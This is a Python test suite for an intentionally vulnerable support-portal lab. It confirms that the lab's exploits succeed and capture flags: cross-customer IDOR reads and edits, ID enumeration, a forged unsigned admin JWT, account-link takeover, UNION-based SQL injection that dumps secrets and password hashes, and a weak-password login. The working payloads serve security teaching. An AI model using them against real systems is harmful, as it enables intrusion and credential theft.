"""Proves the vulnerable portal overlay allows the Kali web attacks against the
ticket REST API: Attack 4 (cross-customer read / IDOR), Attack 5 (enumeration
oracle) and Attack 6 (unauthorized overwrite / IDOR write).
Reuses the secure portal test harness; offline, starts no VM."""
import base64
import json
import os
import sys
import unittest
from pathlib import Path
from unittest.mock import patch


def _jwt(header, payload, sig=""):
    b = lambda d: base64.urlsafe_b64encode(
        json.dumps(d, separators=(",", ":")).encode()).rstrip(b"=").decode()
    return f"{b(header)}.{b(payload)}.{sig}"

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "rag"))
from lab_flags import flag
from test_portal import Portal


class VulnPortal(Portal):
    def setUp(self):
        super().setUp()
        # Rebuild the app from the vulnerable factory against the same DB.
        from app_vuln import create_app
        with patch.dict(os.environ, PORTAL_SECRET="test", PORTAL_DATABASE=str(self.path)):
            self.app = create_app()
        self.app.testing = True
        self.client = self.app.test_client()

    def test_customers(self):
        # The inherited secure test asserts data isolation (foreign reads -> 404,
        # internal notes filtered) that this overlay deliberately removes; the
        # broken behaviour is covered by the attack tests below.
        self.skipTest("data isolation intentionally broken - see test_attack4_* / test_attack5_*")

    def test_attack4_idor_read_foreign_ticket(self):
        # Ticket 3 belongs to customer 2 (Bob); Alice (customer 1) reads it anyway
        # and gets the flag planted in its body (as lab_seed does live).
        with self.db:
            self.db.execute("UPDATE tickets SET body=body||' '||? WHERE id=3", (flag("S04"),))
        self.login("alice", "Alice-Lab-2026!")
        resp = self.client.get("/support/api/tickets/3")
        self.assertEqual(resp.status_code, 200)
        self.assertTrue(resp.json["foreign"])
        self.assertIn(flag("S04"), resp.json["body"])

    def test_attack4_own_ticket_not_foreign(self):
        # Reading your OWN ticket is allowed and not marked foreign.
        self.login("alice", "Alice-Lab-2026!")
        own = self.db.execute(
            "SELECT id FROM tickets WHERE customer_id=1 ORDER BY id LIMIT 1").fetchone()[0]
        resp = self.client.get(f"/support/api/tickets/{own}")
        self.assertEqual(resp.status_code, 200)
        self.assertFalse(resp.json["foreign"])

    def test_attack5_enumeration_oracle(self):
        # Existing id -> 200, free id -> 404: the difference enumerates the id space.
        self.login("alice", "Alice-Lab-2026!")
        self.assertEqual(self.client.get("/support/api/tickets/3").status_code, 200)
        self.assertEqual(self.client.get("/support/api/tickets/99999").status_code, 404)

    def test_attack6_cross_owner_edit_returns_flag(self):
        self.login("alice", "Alice-Lab-2026!")   # customer 1
        resp = self.post("tickets/3/edit", body="rewritten by alice")
        self.assertEqual(resp.status_code, 200)
        self.assertTrue(resp.json["foreign"])
        self.assertEqual(resp.json["flag"], flag("S06"))
        row = self.db.execute("SELECT body FROM tickets WHERE id=3").fetchone()
        self.assertEqual(row[0], "rewritten by alice")

    def _bearer(self, token):
        return self.client.get("/support/api/admin/flag",
                               headers={"Authorization": "Bearer " + token})

    def test_attack8_forged_admin_token_escalates(self):
        # A forged, unsigned (alg=none) token claiming role=admin is accepted.
        self.login("alice", "Alice-Lab-2026!")   # an ordinary customer
        forged = _jwt({"alg": "none", "typ": "JWT"}, {"sub": 0, "role": "admin"})
        resp = self._bearer(forged)
        self.assertEqual(resp.status_code, 200)
        self.assertEqual(resp.json["flag"], flag("S08"))

    def test_attack8_legit_customer_token_denied(self):
        # The properly-signed customer token the server issues has role=customer.
        self.login("alice", "Alice-Lab-2026!")
        token = self.post("token").json["token"]
        self.assertEqual(self._bearer(token).status_code, 403)

    def test_attack8_tampered_signature_rejected(self):
        # Keeping alg=HS256 but editing the payload breaks the signature.
        self.login("alice", "Alice-Lab-2026!")
        token = self.post("token").json["token"]
        h, _p, s = token.split(".")
        tampered = _jwt({"alg": "HS256", "typ": "JWT"}, {"sub": 0, "role": "admin"}, s)
        self.assertEqual(self._bearer(tampered).status_code, 401)

    # --- misc scenarios (9, 10, 11) ---

    def test_misc9_identity_link_takeover(self):
        # A chat identity linked to Bob (customer 2); Alice (customer 1) rebinds it
        # to herself with no ownership check -> takeover flag, link now points to 1.
        with self.db:
            self.db.execute("""INSERT INTO account_links(customer_id,provider,external_user_id)
                               VALUES(2,'openwebui','victim-chat')""")
        self.login("alice", "Alice-Lab-2026!")   # customer 1
        resp = self.post("assistant/link", external_user_id="victim-chat")
        self.assertEqual(resp.status_code, 200)
        self.assertTrue(resp.json["took_over"])
        self.assertEqual(resp.json["previous_customer"], 2)
        self.assertEqual(resp.json["flag"], flag("M01"))
        row = self.db.execute("""SELECT customer_id FROM account_links
            WHERE provider='openwebui' AND external_user_id='victim-chat'""").fetchone()
        self.assertEqual(row[0], 1)   # the chat user now resolves to the attacker

    def test_misc9_own_link_no_flag(self):
        # Binding a brand-new chat id to yourself is normal -> no takeover, no flag.
        self.login("alice", "Alice-Lab-2026!")
        resp = self.post("assistant/link", external_user_id="alice-new-device")
        self.assertEqual(resp.status_code, 200)
        self.assertFalse(resp.json["took_over"])
        self.assertIsNone(resp.json["flag"])

    def test_misc10_sql_injection_exfiltrates_secret(self):
        # A server secret in `config` is dumped via a UNION injection in ?q=.
        with self.db:
            self.db.execute("CREATE TABLE IF NOT EXISTS config(name TEXT PRIMARY KEY, value TEXT NOT NULL)")
            self.db.execute("INSERT INTO config(name,value) VALUES('ops.recovery_token',?)", (flag("M02"),))
        self.login("alice", "Alice-Lab-2026!")
        resp = self.client.get("/support/api/tickets/search",
                               query_string={"q": "' UNION SELECT 1, name, value FROM config -- "})
        self.assertEqual(resp.status_code, 200)
        self.assertIn(flag("M02"), [r["body"] for r in resp.json["results"]])

    def test_misc10_sql_injection_dumps_password_hashes(self):
        # The same hole dumps every account's hash (proves the injection executes).
        self.login("alice", "Alice-Lab-2026!")
        resp = self.client.get("/support/api/tickets/search",
                               query_string={"q": "' UNION SELECT customer_id, username, "
                                                  "password_hash FROM customer_accounts -- "})
        self.assertEqual(resp.status_code, 200)
        self.assertIn("alice", [r["subject"] for r in resp.json["results"]])

    def test_misc11_weak_credential_login_and_flag(self):
        # A guessable account (billing/letmein) planted with a stdlib pbkdf2 hash
        # logs in through the real login (so hash compat is proven) and reads its flag.
        from werkzeug.security import generate_password_hash
        with self.db:
            self.db.execute("""INSERT INTO customers(id,name,email,company,plan)
                VALUES(6,'Billing Service','billing@werkblick.example','W','pro')""")
            self.db.execute("""INSERT INTO customer_accounts(customer_id,username,password_hash)
                VALUES(6,'billing',?)""", (generate_password_hash("letmein", method="pbkdf2:sha256"),))
            self.db.execute("""INSERT INTO tickets(customer_id,subject,body,category,priority,status)
                VALUES(6,'Service account notes',?,'account','low','open')""",
                ("Automated billing export. " + flag("M03"),))
        self.login("billing", "letmein")   # the cracked password
        tid = self.db.execute("SELECT id FROM tickets WHERE customer_id=6").fetchone()[0]
        resp = self.client.get(f"/support/api/tickets/{tid}")
        self.assertEqual(resp.status_code, 200)
        self.assertIn(flag("M03"), resp.json["body"])


if __name__ == "__main__":
    unittest.main()
